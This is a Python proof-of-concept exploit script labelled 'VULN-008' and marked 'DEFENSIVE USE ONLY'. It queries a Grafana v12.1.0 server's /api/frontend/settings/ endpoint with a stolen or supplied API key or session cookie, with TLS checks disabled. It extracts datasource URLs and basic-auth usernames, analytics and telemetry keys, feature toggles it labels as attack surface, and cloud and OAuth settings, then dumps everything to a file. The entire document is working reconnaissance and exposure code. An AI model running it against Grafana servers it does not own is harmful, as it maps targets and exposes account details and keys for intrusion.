#!/usr/bin/env python3
"""
VULN-008: Grafana Frontend Settings Credential Exposure
Grafana v12.1.0 - /api/frontend/settings/ exposes sensitive credentials

DEFENSIVE USE ONLY - For testing your own Grafana instances.
"""

import requests
import json
import sys
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def extract_sensitive_data(base_url, auth_token):
    """Extract sensitive data from frontend settings"""
    print("=== Grafana Frontend Settings Credential Leak PoC ===\n")

    session = requests.Session()
    session.verify = False

    if auth_token.startswith("glsa_"):
        session.headers["Authorization"] = f"Bearer {auth_token}"
    else:
        session.cookies.set("grafana_session", auth_token)

    r = session.get(f"{base_url}/api/frontend/settings/")
    if r.status_code != 200:
        print(f"[-] Failed: HTTP {r.status_code}")
        return

    settings = r.json()

    # Extract datasource credentials
    print("[*] Checking datasource configurations...")
    datasources = settings.get("datasources", {})
    for name, ds in datasources.items():
        ds_url = ds.get("url", "N/A")
        basic_auth = ds.get("basicAuth", False)
        basic_auth_user = ds.get("basicAuthUser", "")
        json_data = ds.get("jsonData", {})
        database = json_data.get("database", "")

        if basic_auth or basic_auth_user or database:
            print(f"\n  [!] Datasource: {name}")
            print(f"      Type: {ds.get('type', 'N/A')}")
            print(f"      URL: {ds_url}")
            if basic_auth:
                print(f"      BasicAuth: ENABLED (user: {basic_auth_user})")
            if database:
                print(f"      Database: {database}")
            if json_data.get("username"):
                print(f"      Username: {json_data['username']}")

    # Extract analytics keys
    print("\n[*] Checking analytics/tracking keys...")
    analytics_keys = [
        "googleAnalyticsId", "googleAnalytics4Id",
        "rudderstackWriteKey", "rudderstackDataPlaneUrl",
        "applicationInsightsConnectionString",
        "applicationInsightsEndpointUrl",
    ]
    for key in analytics_keys:
        value = settings.get(key, "")
        if value:
            print(f"  [!] {key}: {value}")

    # Extract feature toggles (attack surface mapping)
    print("\n[*] Feature toggles (attack surface)...")
    toggles = settings.get("featureToggles", {})
    security_relevant_toggles = [
        "publicDashboards", "correlations", "alertingSimplifiedRouting",
        "externalServiceAccounts", "managedPluginsInstall",
        "pluginsCDNBaseURL", "unifiedStorage",
    ]
    for toggle in security_relevant_toggles:
        if toggle in toggles:
            print(f"  {toggle}: {toggles[toggle]}")

    # Extract AWS config
    print("\n[*] Cloud provider configuration...")
    aws_providers = settings.get("awsAllowedAuthProviders", [])
    aws_assume_role = settings.get("awsAssumeRoleEnabled", False)
    azure_auth = settings.get("azureAuthEnabled", False)

    if aws_providers:
        print(f"  AWS Auth Providers: {aws_providers}")
    if aws_assume_role:
        print(f"  [!] AWS Assume Role: ENABLED")
    if azure_auth:
        print(f"  [!] Azure Auth: ENABLED")

    # Extract OAuth config
    print("\n[*] OAuth configuration...")
    oauth = settings.get("oauth", {})
    for provider, config in oauth.items():
        print(f"  Provider: {provider}")
        print(f"    Name: {config.get('name', 'N/A')}")
        print(f"    Icon: {config.get('icon', 'N/A')}")

    # Save full settings
    with open("frontend_settings_dump.json", "w") as f:
        json.dump(settings, f, indent=2)
    print(f"\n[*] Full settings saved to frontend_settings_dump.json")


if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("Usage: python3 frontend_settings_leak.py <grafana_url> <api_key|session>")
        sys.exit(1)

    extract_sensitive_data(sys.argv[1], sys.argv[2])
